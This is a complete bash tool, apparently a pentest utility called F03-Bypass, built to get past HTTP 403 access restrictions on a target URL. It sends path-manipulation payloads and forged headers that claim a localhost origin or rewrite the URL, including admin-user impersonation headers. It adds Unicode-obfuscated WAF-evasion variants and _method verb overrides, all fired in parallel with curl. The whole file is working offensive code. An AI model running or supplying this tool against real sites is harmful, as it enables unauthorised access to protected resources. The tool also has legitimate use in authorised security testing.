#!/bin/bash

red='\e[31m'
green='\e[32m'
blue='\e[34m'
BOLD_WHITE='\033[1;97m'
cyan='\e[96m'
yellow='\e[33m'
end='\e[0m'
BOLD='\033[1m'
termwidth="$(tput cols)"
default_method="GET"
method=""
max_jobs=5
headers=()
test_mode="url"
post_data=""
filter_sizes=()
filter_regex=""
timeout=10
show_timeouts=true
waf_bypass=false
follow_redirects=false
method_bypass_list=()   # Array con métodos a inyectar (_method=X)
current_bypass_method="" # Variable auxiliar para la iteración

banner() {
    echo -e "${cyan}${BOLD}"
    cat << "EOF"
     _____ ___ ____      ____
    |  ___/ _ \___ \    |  _ \                          
    | |_ | | | |__) |___| |_) |_   _ _ __   __ _ ___ ___
    |  _|| | | |__ <____|  _ <| | | | '_ \ / _` / __/ __|
    | |  | |_| |__) |   | |_) | |_| | |_) | (_| \__ \__ \
    |_|   \___/____/    |____/ \__, | .__/ \__,_|___/___/
                                __/ | |                  
        Coded By @mugh33ra     |___/|_|                  
           X: @mugh33ra
EOF
    echo -e "${end}"
}

help_usage() {
    echo "Usage: $0 -u <url> [options]"
    echo "Options:"
    echo "  -u, --url        Specify <Target_Url>"
    echo "  -m, --method     Specify Method <POST, PUT, PATCH> (Default, GET)"
    echo "  -d, --data       POST data to send with request (e.g., 'param1=value1&param2=value2')"
    echo "  -H, --header     Add custom header (repeatable)"
    echo "  -fs, --filter-size Filter out responses with specific size"
    echo "                   Use multiple times: -fs 1234 -fs 5678"
    echo "                   OR comma-separated: -fs 1234,5678,9999"
    echo "  -fr, --filter-regex Filter out responses matching regex pattern in body (e.g., -fr 'error|forbidden')"
    echo "  -t, --timeout    Request timeout in seconds (default: 10)"
    echo "  -st, --skip-timeout Skip displaying timeout errors (cleaner output)"
    echo "  -r, --redirects  Follow redirects (curl -L); shows final status code"
    echo "  -a, --all        Run URL encode bypass, header bypass, AND alternate method checks"
    echo "  -wb, --waf-bypass Enable WAF bypass techniques (localhost, obfuscation, etc.)"
    echo "  -mb, --method-bypass <METHODS>  Bypass HTTP methods via _method parameter"
    echo "                                   Comma-separated list (e.g., PUT,PATCH) or 'all'"
    echo "                                   'all' uses PUT,PATCH,DELETE for POST; POST,PUT,PATCH,DELETE for GET"
    echo "  -h, --help       Display help and exit"
}

if [[ $# -eq 0 ]]; then
    banner
    echo "[!] Error: use -h/--help for help menu"
    exit 1
fi

while [[ $# -gt 0 ]]; do
    case $1 in
        -u|--url)
            [[ -n $2 && $2 != -* ]] && {
                target=${2%/};
                pat=$(echo $2 | cut -d "/" -f4- );
                base_url=$(echo $2 | cut -d "/" -f1-3);
                shift 2;
            } || { echo "[!] Url is missing"; exit 1; } ;;
        -m|--method)
            [[ -n $2 && $2 != -* ]] && { method=$2; shift 2; } || { echo "[!] Method missing"; exit 1; } ;;
        -d|--data)
            [[ -n $2 && $2 != -* ]] && { post_data=$2; shift 2; } || { echo "[!] Data missing"; exit 1; } ;;
        -H|--header)
            [[ -n $2 && $2 != -* ]] && {
                headers+=("-H" "$2")
                shift 2
            } || { echo "[!] Header missing"; exit 1; } ;;
        -fs|--filter-size)
            [[ -n $2 && $2 != -* ]] && {
                IFS=',' read -ra SIZES <<< "$2"
                for size in "${SIZES[@]}"; do
                    filter_sizes+=("$size")
                done
                shift 2
            } || { echo "[!] Filter size missing"; exit 1; } ;;
        -fr|--filter-regex)
            [[ -n $2 && $2 != -* ]] && { filter_regex=$2; shift 2; } || { echo "[!] Filter regex missing"; exit 1; } ;;
        -t|--timeout)
            [[ -n $2 && $2 != -* ]] && { timeout=$2; shift 2; } || { echo "[!] Timeout value missing"; exit 1; } ;;
        -st|--skip-timeout)
            show_timeouts=false
            shift ;;
        -r|--redirects)
            follow_redirects=true
            shift ;;
        -wb|--waf-bypass)
            waf_bypass=true
            shift ;;
        -a|--all)
            test_mode="all"
            shift ;;
        -mb|--method-bypass)
            [[ -n $2 && $2 != -* ]] && {
                if [[ "$2" == "all" ]]; then
                    if [[ "$method" == "POST" ]]; then
                        method_bypass_list=(PUT PATCH DELETE)
                    else
                        method_bypass_list=(POST PUT PATCH DELETE)
                    fi
                else
                    IFS=',' read -ra method_bypass_list <<< "$2"
                fi
                shift 2
            } || { echo "[!] Method bypass value missing"; exit 1; } ;;
        -h|--help)
            banner; help_usage; exit 0; shift ;;
        *) echo "[!] Unknown flag $1"; exit 1 ;;
    esac
done

method=${method:-$default_method}
[[ ! -f "payloads.txt" ]] && { echo -e "${red}[!] payloads.txt not found${end}"; exit 1; }

if [[ -n "$pat" ]]; then
    header_bypasses=(
        # 127.0.0.1 variants
        "Client-IP: 127.0.0.1"
        "True-Client-IP: 127.0.0.1"
        "Cluster-Client-IP: 127.0.0.1"
        "X-Real-IP: 127.0.0.1"
        "X-Client-IP: 127.0.0.1"
        "X-Remote-IP: 127.0.0.1"
        "X-Remote-Addr: 127.0.0.1"
        "X-Originating-IP: 127.0.0.1"
        "X-ProxyUser-Ip: 127.0.0.1"
        "X-Forwarded-For: 127.0.0.1"
        "X-Forwarded: 127.0.0.1"
        "X-Forwarded-By: 127.0.0.1"
        "X-Forwarded-Host: 127.0.0.1"
        "X-Forwarded-Port: 80"
        "X-Forwarded-Server: 127.0.0.1"
        "Forwarded-For: 127.0.0.1"
        "Redirect: 127.0.0.1"
        "Referer: 127.0.0.1"
        "X-Custom-IP-Authorization: 127.0.0.1"
        "X-True-IP: 127.0.0.1"
        "X-Host: 127.0.0.1"
        "X-Http-Host-Override: 127.0.0.1"
        # localhost variants
        "Client-IP: localhost"
        "True-Client-IP: localhost"
        "Cluster-Client-IP: localhost"
        "X-Real-IP: localhost"
        "X-Client-IP: localhost"
        "X-Remote-IP: localhost"
        "X-Remote-Addr: localhost"
        "X-Originating-IP: localhost"
        "X-ProxyUser-Ip: localhost"
        "X-Forwarded-For: localhost"
        "X-Forwarded: localhost"
        "X-Forwarded-By: localhost"
        "X-Forwarded-Host: localhost"
        "X-Forwarded-Server: localhost"
        "Forwarded-For: localhost"
        "Redirect: localhost"
        "Referer: localhost"
        "X-Custom-IP-Authorization: localhost"
        "X-True-IP: localhost"
        "X-Host: localhost"
        "X-Http-Host-Override: localhost"
        # Path rewrite headers
        "X-Original-URL: ${pat}"
        "X-Rewrite-URL: ${pat}"
        "X-Original-Uri: ${pat}"
        "X-Rewrite-Uri: ${pat}"
    )

    waf_bypass_headers=(
        "X-Forwarded-For: ｌｏｃａｌｈｏｓｔ"
        "X-Real-IP: ｌｏｃａｌｈｏｓｔ"
        "X-Client-IP: ｌｏｃａｌｈｏｓｔ"
        "X-Host: ｌｏｃａｌｈｏｓｔ"
        "X-Forwarded-Host: ｌｏｃａｌｈｏｓｔ"
        "True-Client-IP: ｌｏｃａｌｈｏｓｔ"
        "Client-IP: ｌｏｃａｌｈｏｓｔ"
        "X-Forwarded-For: ①②⑦.⓪.⓪.①"
        "X-Real-IP: ①②⑦.⓪.⓪.①"
        "X-Client-IP: ①②⑦.⓪.⓪.①"
        "True-Client-IP: ①②⑦.⓪.⓪.①"
        "Client-IP: ①②⑦.⓪.⓪.①"
        "X-Forwarded-For: １２７.０.０.１"
        "X-Real-IP: １２７.０.０.１"
        "X-Client-IP: １２７.０.０.１"
        "True-Client-IP: １２７.０.０.１"
        "Client-IP: １２７.０.０.１"
        "X-Host: １２７.０.０.１"
        "X-Forwarded-Host: １２７.０.０.１"
        "X-Forwarded-For: 127。0。0。1"
        "X-Real-IP: 127。0。0。1"
        "X-Client-IP: 127。0。0。1"
        "X-Forwarded-Host: 127。0。0。1"
        "X-Forwarded-For: １２７.0.0.1"
        "X-Real-IP: 127。０。０。１"
        "X-Client-IP: ①②⑦.0.0.1"
        "X-Original-URL: ／${pat}"
        "X-Rewrite-URL: ／${pat}"
        "X-Original-Uri: ／${pat}"
        "X-Rewrite-Uri: ／${pat}"
        "X-Original-URL: ／／${pat}"
        "X-Rewrite-URL: ／／${pat}"
        "X-Original-URL: ‥／${pat}"
        "X-Rewrite-URL: ‥／‥／${pat}"
        "X-Original-URL: ⁄${pat}"
        "X-Rewrite-URL: ⁄⁄${pat}"
        "X-Original-URL: http：／／localhost／${pat}"
        "X-Rewrite-URL: http：／／127。0。0。1／${pat}"
        "X-Original-URL: ／／ｌｏｃａｌｈｏｓｔ／${pat}"
        "X-Rewrite-URL: http：／／１２７．０．０．１／${pat}"
        "X-User: ａｄｍｉｎ"
        "X-Username: ａｄｍｉｎ"
        "X-Authenticated-User: ａｄｍｉｎ"
        "X-User-ID: ａｄｍｉｎ"
        "X-User: ＡＤＭＩＮ"
        "X-Username: ＡＤＭＩＮ"
        "X-User: ªdmin"
        "X-Username: ªdmin"
        "X-Authenticated-User: ªdmin"
        "X-User: adminºr"
        "X-Username: rººt"
        "X-Forwarded-Proto: ｈｔｔｐｓ"
        "X-Forwarded-Scheme: ｈｔｔｐｓ"
        "X-URL-Scheme: ｈｔｔｐｓ"
        "X-Forwarded-For: ｌｏｃａｌｈｏｓｔ|X-Original-URL: ／${pat}"
        "X-Real-IP: １２７。０。０。１|X-Rewrite-URL: ／／${pat}"
        "X-User: ａｄｍｉｎ|X-Forwarded-For: ①②⑦.⓪.⓪.①"
    )
fi

should_filter_size() {
    local size="$1"
    for filter_size in "${filter_sizes[@]}"; do
        if [[ "$size" == "$filter_size" ]]; then
            return 0
        fi
    done
    return 1
}

# ----- Funciones para method bypass -----
build_method_bypass_url() {
    local url="$1"
    if [[ -z "$current_bypass_method" ]]; then
        echo "$url"
    elif [[ "$url" == *"?"* ]]; then
        echo "${url}&_method=${current_bypass_method}"
    else
        echo "${url}?_method=${current_bypass_method}"
    fi
}

build_method_bypass_post_data() {
    local data="$1"
    if [[ -z "$current_bypass_method" ]]; then
        echo "$data"
    elif [[ "$method" == "POST" ]]; then
        if [[ -n "$data" ]]; then
            echo "${data}&_method=${current_bypass_method}"
        else
            echo "_method=${current_bypass_method}"
        fi
    else
        echo "$data"
    fi
}
# ---------------------------------------

run_check() {
    local p="$1"
    local current_p=$(echo "$p" | sed "s|\${pat}|$pat|g")
    local path_is_is_flag=""
    local redirect_flag=""
    local temp_body=""

    [[ "$current_p" =~ (//|/\.\./|\.\./|%2e|%252e|%2f|\\|;) ]] && path_is_is_flag="--path-as-is"
    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

    [[ -n "$filter_regex" ]] && temp_body=$(mktemp)

    # ---- URL y datos finales con method bypass ----
    local final_url=$(build_method_bypass_url "${target}${current_p}")
    local final_data=$(build_method_bypass_post_data "$post_data")

    # Construcción del comando curl
    if [[ -n "$post_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_url" -X "$method" -d "$final_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_url" -X "$method" -d "$final_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        [[ "$show_timeouts" == "true" ]] && echo -e "Payload [ ${yellow}${current_p}${end} ]: ${red}TIMEOUT (${timeout}s)${end}"
        return
    fi

    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ 405 || "$st" =~ 401 || "$st" =~ 429 ]]; then
        color="${blue}"
    elif [[ "$st" =~ ^4[0-9]{2}$ ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    local redir_info=""
    [[ "$follow_redirects" == "true" && -n "$redir_url" ]] && redir_info=" → ${cyan}${redir_url}${end}"

    echo -e "Payload [ ${yellow}${current_p}${end} ]: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " Payload [ ${yellow}${current_p}${end} ]:"
        echo -e " METHOD: '${cyan}${method}${end}'"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        if [[ -n "$post_data" ]]; then
            echo -e " DATA: '${cyan}${final_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $path_is_is_flag -X $method '${final_url}' ${headers[*]} -d '${final_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $path_is_is_flag -X $method '${final_url}' ${headers[*]} -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

run_header_check() {
    local header="$1"
    local current_header=$(echo "$header" | sed "s|\${pat}|$pat|g")
    local redirect_flag=""
    local temp_body=""

    if [[ "$current_header" =~ ^X-(Original|Rewrite)-(URL|Uri): ]]; then
        local test_url="${base_url}/"
    else
        local test_url="${target}"
    fi

    [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"
    [[ -n "$filter_regex" ]] && temp_body=$(mktemp)

    local final_test_url=$(build_method_bypass_url "$test_url")
    local final_data=$(build_method_bypass_post_data "$post_data")

    if [[ -n "$post_data" ]]; then
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag "${headers[@]}" -H "$current_header" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_test_url" -X "$method" -d "$final_data" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag "${headers[@]}" -H "$current_header" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_test_url" -X "$method" -d "$final_data" -H "User-Agent: Mozilla/5.0")
        fi
    else
        if [[ -n "$filter_regex" ]]; then
            local res=$(curl -k -s $redirect_flag "${headers[@]}" -H "$current_header" \
                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_test_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        else
            local res=$(curl -k -s $redirect_flag "${headers[@]}" -H "$current_header" \
                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                --max-time "$timeout" --connect-timeout "$timeout" \
                "$final_test_url" -X "$method" -H "User-Agent: Mozilla/5.0")
        fi
    fi

    local st=$(echo "$res" | cut -d'|' -f1)
    local len=$(echo "$res" | cut -d'|' -f2)
    local redir_url=$(echo "$res" | cut -d'|' -f3)

    if [[ -z "$st" || "$st" == "000" ]]; then
        [[ -n "$temp_body" ]] && rm -f "$temp_body"
        [[ "$show_timeouts" == "true" ]] && echo -e "Header [ ${yellow}${current_header}${end} ]: ${red}TIMEOUT (${timeout}s)${end}"
        return
    fi

    if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
        if grep -qiE "$filter_regex" "$temp_body"; then
            rm -f "$temp_body"
            return
        fi
        rm -f "$temp_body"
    fi

    if should_filter_size "$len"; then
        return
    fi

    if [[ "$st" =~ ^2 ]]; then
        color="${green}"
    elif [[ "$st" =~ ^3 ]]; then
        color="${yellow}"
    elif [[ "$st" =~ ^4 ]]; then
        color="${red}"
    else
        color="${cyan}"
    fi

    local redir_info=""
    [[ "$follow_redirects" == "true" && -n "$redir_url" ]] && redir_info=" → ${cyan}${redir_url}${end}"

    echo -e "Header [ ${yellow}${current_header}${end} ]: ${color}Status: $st, Length: $len${end}${redir_info}"

    if [[ "$st" =~ ^2 ]]; then
        local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
        echo -e "╭${line}╮"
        echo -e " Header [ ${yellow}${current_header}${end} ]:"
        echo -e " METHOD: '${cyan}${method}${end}'"
        [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
        if [[ "$current_header" =~ ^X-(Original|Rewrite)-(URL|Uri): ]]; then
            echo -e " URL: '${cyan}${base_url}/${end}'"
        else
            echo -e " URL: '${cyan}${target}${end}'"
        fi
        if [[ -n "$post_data" ]]; then
            echo -e " DATA: '${cyan}${final_data}${end}'"
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag -X $method '${final_test_url}' ${headers[*]} -H '$current_header' -d '${final_data}' -H 'User-Agent: Mozilla/5.0'${end}"
        else
            echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag -X $method '${final_test_url}' ${headers[*]} -H '$current_header' -H 'User-Agent: Mozilla/5.0'${end}"
        fi
        echo -e "╰${line}╯"
    fi
}

# ==================== NUEVA FUNCIÓN: Métodos alternativos ====================
alternate_method_check() {
    echo -e "${blue}+-------------------------------+${end}"
    echo -e "${cyan}|[+] Alternate Methods Check    |${end}"
    echo -e "${blue}+-------------------------------+${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    # Determinar métodos alternativos según el método original
    local alt_methods=()
    if [[ "$method" == "GET" ]]; then
        alt_methods=(HEAD)
    elif [[ "$method" == "POST" ]]; then
        alt_methods=(PATCH PUT)
    fi

    if [[ ${#alt_methods[@]} -eq 0 ]]; then
        echo -e "${yellow}[i] No alternate methods defined for $method${end}"
        return
    fi

    while IFS= read -r p || [[ -n "$p" ]]; do
        [[ -z "$p" ]] && continue
        local current_p=$(echo "$p" | sed "s|\${pat}|$pat|g")
        local path_is_is_flag=""
        local redirect_flag=""
        [[ "$current_p" =~ (//|/\.\./|\.\./|%2e|%252e|%2f|\\|;) ]] && path_is_is_flag="--path-as-is"
        [[ "$follow_redirects" == "true" ]] && redirect_flag="-L"

        for alt in "${alt_methods[@]}"; do
            (
                local temp_body=""
                [[ -n "$filter_regex" ]] && temp_body=$(mktemp)

                # HEAD no envía cuerpo
                if [[ "$alt" == "HEAD" ]]; then
                    if [[ -n "$filter_regex" ]]; then
                        res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                            -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                            --max-time "$timeout" --connect-timeout "$timeout" \
                            "${target}${current_p}" -X HEAD -H "User-Agent: Mozilla/5.0")
                    else
                        res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                            -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                            --max-time "$timeout" --connect-timeout "$timeout" \
                            "${target}${current_p}" -X HEAD -H "User-Agent: Mozilla/5.0")
                    fi
                else
                    # PATCH/PUT con datos si existen
                    local data_to_send="${post_data}"
                    if [[ -n "$post_data" ]]; then
                        if [[ -n "$filter_regex" ]]; then
                            res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                                --max-time "$timeout" --connect-timeout "$timeout" \
                                "${target}${current_p}" -X "$alt" -d "$data_to_send" -H "User-Agent: Mozilla/5.0")
                        else
                            res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                                --max-time "$timeout" --connect-timeout "$timeout" \
                                "${target}${current_p}" -X "$alt" -d "$data_to_send" -H "User-Agent: Mozilla/5.0")
                        fi
                    else
                        if [[ -n "$filter_regex" ]]; then
                            res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                                -o "$temp_body" -w "%{http_code}|%{size_download}|%{redirect_url}" \
                                --max-time "$timeout" --connect-timeout "$timeout" \
                                "${target}${current_p}" -X "$alt" -H "User-Agent: Mozilla/5.0")
                        else
                            res=$(curl -k -s $redirect_flag $path_is_is_flag "${headers[@]}" \
                                -o /dev/null -w "%{http_code}|%{size_download}|%{redirect_url}" \
                                --max-time "$timeout" --connect-timeout "$timeout" \
                                "${target}${current_p}" -X "$alt" -H "User-Agent: Mozilla/5.0")
                        fi
                    fi
                fi

                local st=$(echo "$res" | cut -d'|' -f1)
                local len=$(echo "$res" | cut -d'|' -f2)
                local redir_url=$(echo "$res" | cut -d'|' -f3)

                if [[ -z "$st" || "$st" == "000" ]]; then
                    [[ -n "$temp_body" ]] && rm -f "$temp_body"
                    [[ "$show_timeouts" == "true" ]] && echo -e "Payload [ ${yellow}${current_p}${end} ] (${cyan}${alt}${end}): ${red}TIMEOUT (${timeout}s)${end}"
                    return
                fi

                if [[ -n "$filter_regex" && -f "$temp_body" ]]; then
                    if grep -qiE "$filter_regex" "$temp_body"; then
                        rm -f "$temp_body"
                        return
                    fi
                    rm -f "$temp_body"
                fi

                if should_filter_size "$len"; then
                    return
                fi

                if [[ "$st" =~ ^2 ]]; then
                    color="${green}"
                elif [[ "$st" =~ ^3 ]]; then
                    color="${yellow}"
                elif [[ "$st" =~ 405 || "$st" =~ 401 || "$st" =~ 429 ]]; then
                    color="${blue}"
                elif [[ "$st" =~ ^4[0-9]{2}$ ]]; then
                    color="${red}"
                else
                    color="${cyan}"
                fi

                local redir_info=""
                [[ "$follow_redirects" == "true" && -n "$redir_url" ]] && redir_info=" → ${cyan}${redir_url}${end}"

                echo -e "Payload [ ${yellow}${current_p}${end} ] (${cyan}${alt}${end}): ${color}Status: $st, Length: $len${end}${redir_info}"

                if [[ "$st" =~ ^2 ]]; then
                    local line=$(printf '%.0s─' $(seq 1 $((termwidth - 2))))
                    echo -e "╭${line}╮"
                    echo -e " Alternate method [ ${cyan}${alt}${end} ] on payload [ ${yellow}${current_p}${end} ]"
                    echo -e " METHOD: '${cyan}${alt}${end}'"
                    [[ "$follow_redirects" == "true" ]] && echo -e " REDIRECTS: ${cyan}enabled (-L)${end}"
                    if [[ "$alt" != "HEAD" && -n "$post_data" ]]; then
                        echo -e " DATA: '${cyan}${data_to_send}${end}'"
                        echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $path_is_is_flag -X $alt '${target}${current_p}' ${headers[*]} -d '${data_to_send}' -H 'User-Agent: Mozilla/5.0'${end}"
                    else
                        echo -e " COMMAND: ${cyan}curl -k -s $redirect_flag $path_is_is_flag -X $alt '${target}${current_p}' ${headers[*]} -H 'User-Agent: Mozilla/5.0'${end}"
                    fi
                    echo -e "╰${line}╯"
                fi
            ) &
            while [[ $(jobs -r | wc -l) -ge $max_jobs ]]; do
                wait -n
            done
        done
    done < "payloads.txt"
    wait
}
# =============================================================================

encode_bypass() {
    echo -e "${blue}+--------------------------------+${end}"
    echo -e "${cyan}|[+] URL Encode Bypass (Parallel)|${end}"
    echo -e "${blue}+--------------------------------+${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    set -f
    while IFS= read -r p || [[ -n "$p" ]]; do
        [[ -z "$p" ]] && continue

        if [[ ${#method_bypass_list[@]} -gt 0 ]]; then
            for mb in "${method_bypass_list[@]}"; do
                current_bypass_method="$mb"
                run_check "$p" &
                while [[ $(jobs -r | wc -l) -ge $max_jobs ]]; do
                    wait -n
                done
            done
        else
            current_bypass_method=""
            run_check "$p" &
            if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
                wait -n
            fi
        fi
    done < "payloads.txt"
    wait
    set +f
}

header_bypass() {
    echo -e "${blue}+----------------------------+${end}"
    echo -e "${cyan}|[+] Header Bypass (Parallel)|${end}"
    echo -e "${blue}+----------------------------+${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for header in "${header_bypasses[@]}"; do
        [[ -z "$header" ]] && continue

        if [[ ${#method_bypass_list[@]} -gt 0 ]]; then
            for mb in "${method_bypass_list[@]}"; do
                current_bypass_method="$mb"
                run_header_check "$header" &
                while [[ $(jobs -r | wc -l) -ge $max_jobs ]]; do
                    wait -n
                done
            done
        else
            current_bypass_method=""
            run_header_check "$header" &
            if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
                wait -n
            fi
        fi
    done
    wait
}

waf_bypass() {
    echo -e "${blue}+---------------------------+${end}"
    echo -e "${cyan}|[+] WAF Bypass (Parallel)  |${end}"
    echo -e "${blue}+---------------------------+${end}"

    if [[ ${#filter_sizes[@]} -gt 0 ]]; then
        echo -e "${yellow}[i] Filtering sizes: ${filter_sizes[*]}${end}"
    fi
    if [[ -n "$filter_regex" ]]; then
        echo -e "${yellow}[i] Filtering regex: ${filter_regex}${end}"
    fi
    echo -e "${yellow}[i] Request timeout: ${timeout}s${end}"
    [[ "$follow_redirects" == "true" ]] && echo -e "${yellow}[i] Following redirects: enabled${end}"

    for header in "${waf_bypass_headers[@]}"; do
        [[ -z "$header" ]] && continue

        if [[ ${#method_bypass_list[@]} -gt 0 ]]; then
            for mb in "${method_bypass_list[@]}"; do
                current_bypass_method="$mb"
                run_header_check "$header" &
                while [[ $(jobs -r | wc -l) -ge $max_jobs ]]; do
                    wait -n
                done
            done
        else
            current_bypass_method=""
            run_header_check "$header" &
            if [[ $(jobs -r | wc -l) -ge $max_jobs ]]; then
                wait -n
            fi
        fi
    done
    wait
}

main() {
    banner

    if [[ "$test_mode" == "url" ]]; then
        encode_bypass
        if [[ "$waf_bypass" == "true" ]]; then
            echo ""
            waf_bypass
        fi
    elif [[ "$test_mode" == "all" ]]; then
        encode_bypass
        echo ""
        header_bypass
        if [[ "$waf_bypass" == "true" ]]; then
            echo ""
            waf_bypass
        fi
        # Nueva fase: métodos alternativos (HEAD para GET, PATCH/PUT para POST)
        echo ""
        alternate_method_check
    fi
}

main
